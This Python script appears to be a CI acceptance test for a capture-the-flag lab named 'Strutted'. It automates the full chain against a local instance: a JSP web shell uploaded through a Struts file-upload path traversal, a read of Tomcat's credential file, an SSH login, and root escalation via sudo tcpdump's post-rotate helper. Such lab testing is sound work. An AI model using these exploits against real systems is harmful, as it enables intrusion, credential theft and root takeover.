#!/usr/bin/env python3
"""Player-side Strutted acceptance for cumulative Web, User and Root stages."""
from __future__ import annotations

import base64
import io
import json
import os
from pathlib import Path
import re
import subprocess
import time
import zipfile
from urllib.request import Request, urlopen
from urllib.error import HTTPError

BASE = os.environ.get("STRUTTED_BASE_URL", "http://127.0.0.1:18080").rstrip("/")
SSH_PORT = os.environ.get("STRUTTED_SSH_PORT", "10022")
ROOT = Path(__file__).resolve().parents[3]
FLAGS = json.loads((ROOT / "labs/strutted/flags/releases/1.0.0.json").read_text(encoding="utf-8"))["flags"]
PROBE = "/strutted-full-chain-probe.jsp"
STAGE = os.environ.get("STRUTTED_STAGE", "root")
if STAGE not in {"web", "user", "root"}:
    raise SystemExit("STRUTTED_STAGE must be web, user or root")


def http(path: str, data: bytes | None = None, headers: dict[str, str] | None = None) -> str:
    request = Request(BASE + path, data=data, headers=headers or {})
    try:
        with urlopen(request, timeout=25) as response:
            body = response.read().decode("utf-8", "replace")
            if response.status != 200:
                raise AssertionError(f"HTTP {path}: unexpected status {response.status}")
            return body
    except HTTPError as error:
        raise AssertionError(f"HTTP {path}: {error.code}: {error.read().decode('utf-8','replace')[:300]}") from error


def ssh(command: str, password: str) -> str:
    env = os.environ.copy()
    env["SSHPASS"] = password
    result = subprocess.run(
        [
            "sshpass", "-e", "ssh",
            "-p", SSH_PORT,
            "-o", "BatchMode=no",
            "-o", "StrictHostKeyChecking=no",
            "-o", "UserKnownHostsFile=/dev/null",
            "-o", "LogLevel=ERROR",
            "-o", "ConnectTimeout=10",
            "james@127.0.0.1",
            command,
        ],
        env=env,
        capture_output=True,
        text=True,
        timeout=35,
    )
    if result.returncode != 0:
        raise AssertionError("SSH command failed: " + result.stderr[-500:])
    return result.stdout.strip()


def verify_public_source_archive() -> None:
    request = Request(BASE + "/download.action")
    with urlopen(request, timeout=20) as response:
        archive = response.read()
    with zipfile.ZipFile(io.BytesIO(archive)) as bundle:
        pom = bundle.read("pom.xml").decode("utf-8", "replace")
        struts = bundle.read("src/main/resources/struts.xml").decode("utf-8", "replace")
    if "<struts2.version>6.3.0.1</struts2.version>" not in pom:
        raise AssertionError("Public source archive did not disclose the expected Struts version")
    if '<interceptor-ref name="fileUpload">' not in struts:
        raise AssertionError("Public source archive did not expose the legacy file-upload configuration")
    print("PASS: public source archive reveals Struts 6.3.0.1 and legacy file-upload configuration")


def upload_probe() -> str | None:
    verify_public_source_archive()
    credential_probe = (
        'out.print(Files.readString(Paths.get("/etc/tomcat9/tomcat-users.xml")));'
        if STAGE in {"user", "root"} else ""
    )
    jsp = (
        '<%@ page contentType="text/plain" %>'
        '<%@ page import="java.nio.file.*" %>'
        '<%@ page import="java.sql.*" %>'
        '<% out.print("STRUTTED_USER=" + System.getProperty("user.name") + "|");'
        + credential_probe
        + 'try(Connection c=DriverManager.getConnection("jdbc:sqlite:/var/lib/strutted/data/url_mappings.db");'
        'PreparedStatement p=c.prepareStatement("SELECT CONFIG_VALUE FROM APP_CONFIG WHERE CONFIG_KEY = \'web_flag\'");'
        'ResultSet r=p.executeQuery()){if(r.next())out.print("|WEB_FLAG=" + r.getString(1));} %>'
    ).encode()
    boundary = "----TTPStruttedFullChain"
    body = (
        f"--{boundary}\r\n"
        'Content-Disposition: form-data; name="Upload"; filename="probe.jpg"\r\n'
        "Content-Type: image/jpeg\r\n\r\n"
    ).encode() + b"\xff\xd8\xff" + jsp + (
        f"\r\n--{boundary}\r\n"
        'Content-Disposition: form-data; name="top.UploadFileName"\r\n\r\n'
        "../../strutted-full-chain-probe.jsp"
        f"\r\n--{boundary}--\r\n"
    ).encode()
    upload = http(
        "/upload.action",
        data=body,
        headers={"Content-Type": f"multipart/form-data; boundary={boundary}"},
    )
    if "Your image is ready" not in upload:
        raise AssertionError("Native Struts upload did not accept the player-generated probe")

    last = ""
    for _ in range(20):
        try:
            last = http(PROBE)
            if "STRUTTED_USER=tomcat" in last and FLAGS["web"] in last:
                break
        except AssertionError:
            time.sleep(1)
    if "STRUTTED_USER=tomcat" not in last:
        raise AssertionError("Uploaded JSP did not execute as the real tomcat service identity")
    if FLAGS["web"] not in last:
        raise AssertionError("Uploaded JSP did not retrieve the exact Web Flag from the real SQLite APP_CONFIG")

    if STAGE == "web":
        print("PASS: public HTTP -> genuine Struts upload flaw -> tomcat execution -> exact Web Flag")
        return None

    match = re.search(r'<user username="admin" password="([^"]+)"', last)
    if not match:
        raise AssertionError("Tomcat configuration exposed through the Web foothold did not contain the documented sample credential")
    password = match.group(1)
    if not password:
        raise AssertionError("Recovered SSH credential is empty")
    print("PASS: public HTTP -> genuine Struts upload flaw -> tomcat execution -> exact Web Flag and SSH credential")
    return password


def main() -> None:
    if STAGE != "web" and not Path("/usr/bin/sshpass").exists():
        raise SystemExit("sshpass is required by the CI player client")
    password = upload_probe()
    if STAGE == "web":
        print("STRUTTED_WEB_STAGE=PASS")
        return

    identity_and_user = ssh("id -un && cat /home/james/user.txt", password).splitlines()
    if identity_and_user != ["james", FLAGS["user"]]:
        raise AssertionError("Recovered Tomcat configuration credential did not yield james and the exact User Flag")
    print("PASS: Web Flag + SSH james + exact User Flag")

    if STAGE == "user":
        print("STRUTTED_USER_STAGE=PASS")
        return

    helper = (
        "#!/bin/sh\n"
        "set -eu\n"
        'echo "uid=$(id -u)" > /home/james/.ttp-strutted-root-proof\n'
        "cat /root/root.txt >> /home/james/.ttp-strutted-root-proof\n"
        "chmod 0644 /home/james/.ttp-strutted-root-proof\n"
    ).encode()
    encoded = base64.b64encode(helper).decode("ascii")
    ssh(
        "printf '%s' '" + encoded + "' | base64 -d > /home/james/.ttp-strutted-root-helper.sh "
        "&& chmod 0700 /home/james/.ttp-strutted-root-helper.sh",
        password,
    )
    root_proof = ssh(
        "set -eu; "
        "rm -f /home/james/.ttp-strutted-*.pcap /home/james/.ttp-strutted-root-proof; "
        "sudo -n /usr/sbin/tcpdump -ln -i lo -w /home/james/.ttp-strutted-%S.pcap -G 1 -W 2 "
        "-z /home/james/.ttp-strutted-root-helper.sh -Z root >/tmp/ttp-strutted-tcpdump.log 2>&1 & "
        "capture=$!; "
        "for attempt in 1 2 3 4; do curl -fsS http://127.0.0.1/ >/dev/null; sleep 1; done; "
        "wait $capture; "
        "test -s /home/james/.ttp-strutted-root-proof; "
        "cat /home/james/.ttp-strutted-root-proof",
        password,
    ).splitlines()
    if root_proof != ["uid=0", FLAGS["root"]]:
        raise AssertionError("Real tcpdump post-rotation helper did not run as root and retrieve the exact Root Flag")
    ssh("rm -f /home/james/.ttp-strutted-root-helper.sh /home/james/.ttp-strutted-root-proof", password)
    print("PASS: SSH james -> real sudo tcpdump post-rotation helper -> UID 0 -> exact Root Flag")
    print("STRUTTED_ROOT_STAGE=PASS (Web + User + Root Flags)")


if __name__ == "__main__":
    main()
